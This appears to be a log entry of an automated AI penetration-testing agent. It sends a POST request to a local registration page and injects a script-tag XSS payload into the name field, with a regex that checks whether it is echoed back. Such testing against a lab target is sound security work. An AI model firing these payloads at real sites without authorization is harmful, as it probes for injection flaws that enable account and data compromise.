# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试注册页POST name字段注入script标签XSS

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查POST name字段注入是否被原样回显","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32790/accounts/register/step1/\", \"method\": \"POST\", \"headers\": \"Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg\", \"post-params\": \"csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg\u0026name=\u003cscript\u003ealert(document.domain)\u003c/script\u003e\u0026password=testpass1234\", \"redirect-times\": 0, \"keyword\": \"\u003cscript\u003e\", \"regexp-match\": \"\u003cscript\u003ealert\\\\(document\\\\.domain\\\\)\u003c/script\u003e|\u003cimg src=x onerror=alert\\\\(1\\\\)\u003e|Content-Security-Policy|X-XSS-Protection\", \"show-request\": \"yes\", \"timeout\": 10, \"https\": \"auto\"}","human_readable_thought":"测试注册页POST name字段注入script标签XSS","identifier":"reg_xss_post_name_script","next_movements":[{"id":"reg_xss_get_img","op":"done"},{"id":"reg_xss_post_name_script","op":"doing"}]}
```

